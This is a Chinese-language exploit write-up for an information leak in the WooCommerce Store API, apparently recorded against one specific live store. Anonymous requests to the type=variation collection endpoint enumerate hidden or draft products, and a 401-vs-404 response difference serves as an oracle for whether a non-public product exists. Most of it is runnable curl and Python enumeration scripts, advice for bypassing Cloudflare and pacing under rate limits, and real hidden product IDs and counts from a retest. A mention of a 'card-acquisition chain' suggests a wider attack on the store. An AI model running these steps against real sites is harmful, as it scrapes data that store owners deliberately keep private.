# WooCommerce Store API 变体集合端点匿名读非公开商品目录 + 非公开商品存在性预言机

## 一句话

`/wp-json/wc/store/v1/products?type=variation` 这个**集合型**端点不校验父商品可见性，匿名即可全量枚举「非公开（草稿/隐藏/私有）」父商品下的所有变体（名称/SKU/Region-Value 属性/定价/图片 URL）；同时 `/wp-json/wp/v2/product/{id}` 的 **401 vs 404** 构成稳定的「非公开商品存在性」二态 oracle。单条 `/products/{id}` 与 `?include=` 均已收敛，不泄露。

## 适用条件（前置）

- 目标为 WordPress + WooCommerce，Store API 可达（`/wp-json/wc/store/v1/products` 允许匿名 GET）。
- 零凭据：不需要 Cookie / Cart-Token / nonce / 登录。
- **必须直连源站**：`curl --noproxy '*'`（或 requests `trust_env=False`）。走住宅/平台代理时该站常被 Cloudflare 返回 `Just a moment...` 挑战页，会把 401/404 全污染成 403，是本类目标最常见的假阴性来源。
- 带桌面浏览器 UA；单线程 0.5–1.5s/请求即可，无需并发。

## 复现步骤

```bash
T=https://<host>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# 0) 基线：确认 REST 可达且在吐业务 JSON（不是 Cloudflare 挑战页）
curl -sk -m 30 --noproxy '*' -A "$UA" -o /dev/null -w '[products %{http_code} %{size_download}]\n' \
  "$T/wp-json/wc/store/v1/products?per_page=1"
```

### 1) 全量拉变体集合（泄露本体）

```bash
for p in $(seq 1 10); do
  curl -sk -m 40 --noproxy '*' -A "$UA" -H 'Accept: application/json' \
    "$T/wp-json/wc/store/v1/products?type=variation&per_page=100&page=$p&orderby=id&order=asc" \
    -o "variations_p$p.json"
  [ "$(python3 -c "import json,sys;print(len(json.load(open('variations_p$p.json'))))")" -eq 0 ] && break
  sleep 1
done
python3 - <<'EOF'
import json,glob,collections
vs=[];seen=set()
for f in sorted(glob.glob('variations_p*.json')):
    for v in json.load(open(f)):
        if v['id'] not in seen: seen.add(v['id']); vs.append(v)
print('distinct variations:',len(vs))
print('distinct parents:',len({v.get('parent') for v in vs}))
print(collections.Counter(v.get('parent') for v in vs).most_common(10))
EOF
```

判据：多页 HTTP 200，`distinct variations` 数百条，每条含 `id / name / parent / type:"variation" / variation:"Region: ..., Value: ..." / sku / prices / price_html / images / is_purchasable / is_in_stock`。取任意 `parent` 值即为下一步候选。

### 2) 父商品存在性 oracle（401 vs 404）

```bash
for id in 194 18147 21306 999999 24260; do
  printf '%s -> ' "$id"
  curl -sk -m 20 --noproxy '*' -A "$UA" -w ' [http=%{http_code} bytes=%{size_download}]\n' \
    "$T/wp-json/wp/v2/product/$id"
done
```

判定表（三者缺一不可）：

| 响应 | 含义 |
|---|---|
| `401 {"code":"rest_forbidden","message":"Sorry, you are not allowed to do that.","data":{"status":401}}` | **post 存在，但当前匿名用户无权读取** → 非公开商品 |
| `404 {"code":"rest_post_invalid_id","message":"Invalid post ID."...}` | 不存在（阴性对照） |
| `200` + 商品 JSON | 公开商品（正控） |

实测样本（本靶标）：194 → 401；999999 / 24260 → 404；公开商品 21443 → `/wc/store/v1/products/21443` 200 / 14539B。

### 3) 按父过滤，坐实「非公开父的变体无鉴权可读」

```bash
curl -sk -m 40 --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  "$T/wp-json/wc/store/v1/products?type=variation&parent=194&per_page=100" | head -c 1200
```

判据：HTTP 200 + 数组非空，字段完整。若返回 403 或 `[]`，该父商品不成立（见证伪条件）。

### 4) 收敛性对照（证明只有「集合型变体分支」漏，单条/inc​lude 不漏）

```bash
# 单条：非公开与不存在同形 → 不泄露
curl -sk -m 20 --noproxy '*' -A "$UA" "$T/wp-json/wc/store/v1/products/194"
#   -> 404 {"code":"woocommerce_rest_product_invalid_id"}（与 /products/999999 完全同形）
# include：非公开 ID 被过滤成空数组
curl -sk -m 20 --noproxy '*' -A "$UA" "$T/wp-json/wc/store/v1/products?include=194,18147,21306,21484&per_page=100"
#   -> 200 []
```

这两条是**定位到具体分支**的关键：说明不是整站越权，而是 `type=variation` 的集合查询没有按父商品的 `post_status`/可见性过滤。

## 判据汇总（成立需同时满足）

1. `?type=variation` 多页 200，变体条数可观，且 `parent` 指向的 ID 里存在 401 的。
2. 对这些父 ID，`/wp/v2/product/{id}` 稳定返回 401 `rest_forbidden`；随机/不存在 ID 稳定 404 `rest_post_invalid_id`（字节数可近似相同，必须比 `code`/`status`，不能只看长度）。
3. `?type=variation&parent={401-id}` 200 且返回非空完整变体对象。
4. `/wc/store/v1/products/{401-id}` 与 `/products/999999` 同为 404，`?include=` 返回 `[]`（收敛对照）。
5. 排除「其实是公开商品」：`/wp/v2/product?per_page=100&status=any` 应返回 `400 rest_invalid_param` + `params.status:"Status is forbidden."`（`rest_forbidden_status`），说明非公开状态列表不可枚举，401 不是 status 参数被拒造成的假象。若该站允许匿名 `status=any|draft|private` 枚举，则直接列非公开商品，本 oracle 无增量价值，但信息泄露本体仍成立。

## 失败时的常见原因

- **全是 403 / `Just a moment...` / `Attention Required`**：走了代理或出口被 Cloudflare 风控。改 `--noproxy '*'` 直连；或先用 `-o /dev/null -w '%{http_code} %{size_download}'` 看是否拿到大页面/业务 JSON。
- **`rest_no_route` / 404 于 `/wc/store/v1/products`**：Store API 被禁用、被安全插件摘除，或站点不是 WooCommerce（改看 `/wp-json/` 的 `namespaces` 是否有 `wc/store/v1`）。
- **`?type=variation` 返回空数组**：该站没有可变商品，或 WooCommerce 版本已修复（较新版本在 Store API 对 variation 增加了父商品可见性过滤）。此时换查 `/wp-json/wc/store/v1/products?type=variation` 是否还有其它分支参数（`parent`、`attribute_*`）。
- **`/wp/v2/product/{id}` 全部 404 而不是 401**：该站把 `product` 自定义 post type 的 REST base 改了，或 `show_in_rest=false`。先 `GET /wp-json/wp/v2/types` 找真实 rest_base。
- **401/404 字节数完全一样**：不要用长度做判据，解析 JSON 的 `code` 字段（`rest_forbidden` vs `rest_post_invalid_id`）。
- **IP 被限速**：单线程、≥0.5s 间隔、按 `page` 顺序拉；不要把 607 条拆成并发。

## 影响与边界（不要夸大）

- **可得**：非公开父商品的完整目录元数据（名称、SKU、语言/面额变体矩阵、Region/Value 属性、定价、图片路径），以及非公开商品 ID 的存在性 oracle（可配合 ID 段扫描测绘未上架/下架商品）。
- **不可得**：订单读写、交付文件、价格篡改、发卡。实测 166 条隐藏父变体的 `is_purchasable` 全部为 `false`，无法加入购物车、无法落单，与获卡主链无交集 → 定 **low**。
- 之所以仍值得记录：这是可复现的「非公开数据匿名可读」访问控制缺口（不是版本 CVE），且当 REST `status` 枚举被封时，它往往是该站**唯一**能匿名探测非公开商品存在性的通道。

## 证伪条件

- `/wp-json/wp/v2/product/{id}` 返回 200（说明该商品实为公开）或 404（说明不存在）；
- 或 `?type=variation&parent={id}` 返回 403/空数组；
- 或所有「隐藏」变体的父 ID 都能在 `/wc/store/v1/products` 公开列表中找到；
- 或 `?type=variation` 全量里所有 parent 都对应 200 的公开商品。

任一条成立，则本条不成立。本靶标实测 22 个父 ID 全部稳定 401、变体端点全部 200 且字段完整、`include` 全部为空，三者互相印证。

## 本靶标实测计数（2026-11-10 复测）

- 变体总量（去重）：**607** 条，60 个不同 `parent`。
- 公开父（`/wp/v2/product/{id}` = 200）：**37** 个，**366** 条变体。
- 非公开父（= 401）：**22** 个，**166** 条变体。
  父 ID：194, 18147, 21306, 21327, 21349, 21361, 21372, 21405, 21412, 21419, 21420, 21429, 21431, 21444, 21454, 21464, 21474, 21484, 21498, 21513, 21533, 21552。
- `parent=0` 空壳变体：75 条（name/sku/variation 全空，`is_purchasable=false`，Shopify 风格占位，不构成泄露）。
- 隐藏变体中 `is_purchasable=true` 的数量：**0**。

> 注：原始 finding 摘要写「241 条」，本次全量分页去重与按父逐个求和两种口径均为 166（607 总量一致），以 166 为准，241 疑为原统计口径误差。